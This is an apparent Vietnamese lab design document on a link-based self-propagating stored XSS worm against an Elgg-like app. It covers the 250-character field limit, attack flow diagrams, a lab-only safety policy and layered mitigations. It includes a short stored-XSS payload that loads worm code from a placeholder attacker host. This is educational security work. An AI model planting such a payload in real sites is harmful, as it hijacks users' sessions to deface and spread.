# Kiến trúc & cơ chế Self-Propagation XSS Worm

> **Trạng thái tài liệu:** Giai đoạn 1 (tài liệu + môi trường mô phỏng).
> Một số nội dung là **GIẢ ĐỊNH** chưa xác minh trên ứng dụng lab thật — được đánh dấu rõ bằng `⚠️ GIẢ ĐỊNH`.
>
> 🆕 **Cập nhật:** Lab cục bộ `lab/` đã hiện thực hoá các endpoint/CSRF token giả lập giống Elgg
> (`/action/friends/add`, `/action/profile/edit`, `elgg.security.token`) và được kiểm thử end-to-end
> **27/27 PASS**, xác minh bằng Chromium headless. Hướng dẫn đầy đủ: [lab_report.md](lab_report.md).

---

## 0. Phân biệt ĐÃ XÁC MINH / GIẢ ĐỊNH

| Nội dung | Trạng thái |
|---|---|
| Yêu cầu đề bài (đề bài.md) | ✅ Đã đọc & bám sát |
| Workspace ban đầu có mã nguồn ứng dụng lab | ❌ KHÔNG có (chỉ có đề bài.md) |
| Ứng dụng mục tiêu là **SEED Labs Elgg** | ⚠️ GIẢ ĐỊNH — chưa xác nhận môi trường thực tế |
| Tên action/endpoint (`action/profile/edit`, `action/friends/add`) | ⚠️ GIẢ ĐỊNH theo Elgg — phải kiểm tra lại khi có app |
| Tên biến CSRF token (`elgg.security.token`, `__elgg_ts`, `__elgg_token`) | ⚠️ GIẢ ĐỊNH theo Elgg |
| Giới hạn 250 ký tự nằm ở client hay server | ⚠️ CHƯA XÁC MINH (là một ca kiểm thử) |

Mọi mô tả "worm tấn công thật" trong tài liệu này là **phân tích lý thuyết**. Phần triển khai thực tế trong workspace (`webroot/w.js`) **chỉ là mô hình mô phỏng trên dữ liệu giả lập**, không gửi request sửa đổi tài khoản thật và không phát tán payload.

---

## 1. Khái niệm nền

### 1.1 Stored XSS (Cross-Site Scripting lưu trữ)
Lỗ hổng xảy ra khi ứng dụng **lưu** dữ liệu do người dùng nhập (ví dụ trường *Brief Description* của hồ sơ) rồi **hiển thị lại cho người dùng khác mà không mã hóa output (HTML encoding)**. Nếu dữ liệu chứa thẻ HTML/JS, trình duyệt của người xem sẽ **thực thi** mã đó trong ngữ cảnh (origin) của ứng dụng — tức là với cookie/phiên đăng nhập của nạn nhân.

Khác với Reflected XSS (mã nằm trong URL, chỉ ảnh hưởng người bấm link), Stored XSS **nằm sẵn trong máy chủ** và tấn công mọi người xem trang → là nền tảng để xây dựng worm.

### 1.2 XSS Worm
Là đoạn mã XSS có khả năng **tự nhân bản**: khi chạy trong phiên của nạn nhân, nó không chỉ gây hại một lần mà còn **ghi chính nó vào hồ sơ của nạn nhân**. Nhờ đó, người tiếp theo xem hồ sơ nạn nhân lại bị lây, tạo hiệu ứng lan truyền theo cấp số nhân (ví dụ lịch sử: worm *Samy* trên MySpace, 2005).

### 1.3 Self-Propagation (tự lan truyền)
Điều kiện để một XSS trở thành *worm*: trong lúc chạy, mã phải **sao chép payload của chính nó vào kho dữ liệu của nạn nhân** (ở đây là trường *Brief Description*). Có hai kiểu:

- **Self-contained worm:** nhúng toàn bộ mã JS vào trường hồ sơ và dùng kỹ thuật DOM để tự đọc lại chính mình (`document.body.innerHTML`, `script.innerHTML`...). Payload rất dài.
- **Link-based worm (dùng ở bài này):** trong hồ sơ chỉ đặt **một con trỏ** `<script src=...>` tới file JS đặt ngoài. Payload cực ngắn, dễ lọt giới hạn 250 ký tự. File JS bên ngoài chứa toàn bộ logic.

### 1.4 Định danh lỗ hổng theo chuẩn (OWASP / CWE)
Để báo cáo có tính học thuật, phân loại lỗ hổng theo taxonomy công nghiệp:

| Thành phần của worm | Phân loại | Mã tham chiếu |
|---|---|---|
| Chèn & lưu script vào Brief Description | **Stored/Persistent XSS** — OWASP **A03:2021 Injection** | **CWE-79** (Improper Neutralization of Input During Web Page Generation) |
| Tự động kết bạn / sửa hồ sơ bằng phiên nạn nhân | **CSRF** — lạm dụng request thay đổi trạng thái | **CWE-352** |
| Guard/so khớp khi worm tự đọc lại chính nó | (DOM) — tham chiếu | **CWE-80/CWE-83** biến thể |

> Theo OWASP, XSS có **root cause** là *insufficient output encoding, lack of input sanitization*; **impact** gồm *session hijacking, credential theft, website defacement*; **mitigation** gồm *output encoding, Content Security Policy (CSP), input sanitization*. Worm trong bài là sự **kết hợp XSS (CWE-79) + CSRF (CWE-352)**: XSS đưa mã chạy trong phiên nạn nhân, còn các thao tác sửa hồ sơ/kết bạn là các request kiểu CSRF được phát đi *từ bên trong* phiên đó.

---

## 2. Khó khăn do giới hạn 250 ký tự

Self-contained worm trong bài giảng thường dài **trên 1000 ký tự**, không thể nhét vào trường *Brief Description* (tối đa 250).

**Hướng giải quyết (link-based):** chỉ lưu con trỏ ngoài. Payload tối thiểu:

```
<script src=http://<ATTACKER_IP>:<PORT>/w.js></script>
```

Kỹ thuật rút gọn (*Payload Length Restriction Bypass*):
1. **Bỏ dấu nháy** quanh URL (HTML cho phép nếu URL không chứa khoảng trắng).
2. **Dùng IP + cổng ngắn + tên file ngắn** (`w.js` thay vì `xssworm.js`).
3. Toàn bộ "trọng lượng" của worm dời sang file `w.js` ngoài → trường hồ sơ chỉ còn vài chục ký tự.

> ⚠️ GIẢ ĐỊNH cần kiểm thử: giới hạn 250 có thể chỉ nằm ở thuộc tính `maxlength` phía client. Nếu vậy, có thể vượt bằng cách gửi HTTP request trực tiếp (không qua form). Đây là ca kiểm thử T3 trong `test_cases.md`. Trong Giai đoạn 1 ta **không** thực hiện việc này trên app thật.

File `payload/brief_description.txt` chứa payload minh họa; dùng `payload/check_length.py` để xác minh độ dài ≤ 250.

### 2.1 Phân biệt ba loại "giới hạn" (tránh nhầm lẫn)
Khi nói "giới hạn 250 ký tự", cần phân biệt rõ ba thứ khác nhau:

1. **Giới hạn độ dài của TRƯỜNG DỮ LIỆU (250 ký tự).** Đây là ràng buộc của *trường Brief Description* trên ứng dụng — giới hạn số ký tự chuỗi HTML được **lưu** vào hồ sơ. Đây chính là ràng buộc mà bài tập phải vượt (bằng cách để payload trỏ ra ngoài).
2. **Giới hạn tải tài nguyên (resource load).** File JavaScript nằm trên web server ngoài **không bị** ràng buộc 250 ký tự — nó có thể dài tùy ý. Trình duyệt tải nó qua một request HTTP riêng, độc lập với độ dài trường hồ sơ. Vì vậy "con trỏ" trong hồ sơ ngắn, còn "trọng lượng" worm nằm ở file ngoài.
3. **Chính sách thực thi JavaScript của trình duyệt.** Việc mã có **chạy** hay không phụ thuộc Same-Origin Policy, CSP và việc output có bị encode hay không — hoàn toàn tách biệt với giới hạn ký tự. Một payload ngắn, lọt giới hạn 250, vẫn có thể **không chạy** nếu CSP chặn `script-src` ngoài hoặc nếu output bị HTML-encode.

Tóm lại: giảm độ dài chuỗi lưu trong trường hồ sơ (điểm 1) là một chuyện; mã có tải được (điểm 2) và có được phép thực thi (điểm 3) là hai chuyện độc lập, quyết định bởi cấu hình ứng dụng/trình duyệt.

---

## 3. Sơ đồ kiến trúc (link-based worm)

```mermaid
flowchart LR
    subgraph LAB["🧪 MẠNG LAB (cô lập, do nhóm kiểm soát)"]
        V["Trình duyệt NẠN NHÂN<br/>(đã đăng nhập ứng dụng)"]
        APP["Ứng dụng web mục tiêu<br/>(⚠️ GIẢ ĐỊNH: Elgg)<br/>- lưu Brief Description<br/>- action sửa profile / kết bạn"]
        WS["Web server tấn công<br/>python3 -m http.server<br/>host file w.js"]
    end

    V -->|"1. Xem profile chứa<br/>&lt;script src=...&gt; (≤250)"| APP
    APP -->|"2. Trả HTML chưa encode"| V
    V -->|"3. GET /w.js"| WS
    WS -->|"4. Trả nội dung worm"| V
    V -->|"5. (lý thuyết) POST kết bạn + sửa profile<br/>bằng cookie nạn nhân"| APP

    note["⚠️ Bước 5 chỉ là phân tích lý thuyết.<br/>webroot/w.js trong repo KHÔNG gửi request thật —<br/>chỉ mô phỏng trên dữ liệu giả lập."]
```

## 4. Luồng hoạt động từng bước (sequence)

```mermaid
sequenceDiagram
    autonumber
    participant A as Attacker (Samy)
    participant APP as Ứng dụng web (⚠️ giả định Elgg)
    participant V as Nạn nhân (Alice)
    participant WS as Web server tấn công

    A->>APP: Đặt payload <script src=.../w.js> vào Brief Description (seed)
    Note over APP: Payload được LƯU (Stored XSS)
    V->>APP: Đăng nhập & xem profile của Samy
    APP-->>V: HTML profile (payload chưa bị encode)
    V->>WS: GET /w.js
    WS-->>V: Nội dung worm (JS)
    Note over V: JS chạy trong origin ứng dụng,<br/>đọc CSRF token từ trang
    V->>APP: POST kết bạn với Samy (cookie Alice)
    V->>APP: POST sửa About me = "Tài khoản này đã bị Hack bởi <MSV>"
    V->>APP: POST ghi lại payload vào Brief Description của Alice
    Note over APP: Profile Alice giờ mang payload → lây tiếp cho người xem sau
```

---

## 5. Điều kiện để mã được thực thi

1. Output **không bị HTML-encode** (nếu encode → chỉ hiện text `&lt;script&gt;`, không chạy).
2. **Không bị CSP** chặn `script-src` từ origin ngoài.
3. Web server tấn công **reachable** trong mạng lab và trả đúng `Content-Type: application/javascript`.
4. Mã chạy **same-origin** với ứng dụng → đọc được CSRF token và gửi request kèm cookie.

---

## 6. Môi trường thử nghiệm vs hệ thống thực tế

| Khía cạnh | Môi trường thử nghiệm (được phép) | Hệ thống thực tế (KHÔNG làm) |
|---|---|---|
| Đối tượng | Tài khoản giả lập do nhóm tạo trong VM/lab cô lập | Tài khoản người dùng thật |
| Mạng | Mạng nội bộ cô lập, không ra Internet | Mạng công cộng |
| `webroot/w.js` | Mô phỏng trên dữ liệu giả, chỉ ghi log | Không deploy mã tự lan truyền |
| Phát tán | Không phát tán; minh họa khái niệm trên mock data | Cấm tuyệt đối |
| Video | Quay trong lab, YouTube **unlisted** | Không công khai |

**Nguyên tắc an toàn:** mọi hành vi tấn công thật (nếu nhóm thực hiện ở Giai đoạn 2) chỉ được làm trong **máy ảo cô lập**, trên **tài khoản giả lập**, và **không bao giờ** nhắm vào tài khoản người thật hay hệ thống ngoài.

---

## 7. Biện pháp phòng chống (Mitigation)

Theo hướng OWASP (A03 Injection/XSS, CWE-79) và CSRF (CWE-352), chặn worm theo nhiều lớp:

| Lớp | Biện pháp | Cơ chế chặn worm |
|---|---|---|
| **Output** | **HTML output encoding** (escape `< > " '`) | Payload hiển thị dạng text, `<script>` không chạy → **chặn tận gốc** (ca T2 sẽ FAIL) |
| **Input** | **Sanitization** whitelist (vd HTMLPurifier) | Loại bỏ thẻ `script`/thuộc tính `onerror` trước khi lưu |
| **Trình duyệt** | **Content Security Policy** `script-src 'self'` (+ nonce) | Chặn tải `w.js` từ origin ngoài → mã không được thực thi (T4/T5 FAIL) |
| **Request** | **Anti-CSRF token** đúng cách + kiểm `Origin`/`Referer` + cookie `SameSite` | Dù JS chạy, các POST sửa hồ sơ/kết bạn bị từ chối (chặn phần CWE-352) |
| **Thiết kế** | Không render HTML thô ở trường mô tả; dùng Markdown an toàn | Giảm bề mặt tấn công |

### Lưu ý chuyên sâu — vì sao HttpOnly KHÔNG đủ để chặn worm này
Cookie `HttpOnly` ngăn JavaScript **đọc** cookie (chống đánh cắp cookie), nhưng **không** chặn được worm kiểu này: worm không cần đọc cookie — nó chỉ cần chạy **same-origin** và để trình duyệt **tự đính kèm** cookie phiên vào các request do nó phát ra. Vì vậy phải dựa vào **output encoding + CSP** (chặn mã chạy) và **anti-CSRF + SameSite** (chặn request trái phép), chứ không trông cậy vào `HttpOnly`. Đây là điểm dễ nhầm khi phân tích phòng chống.
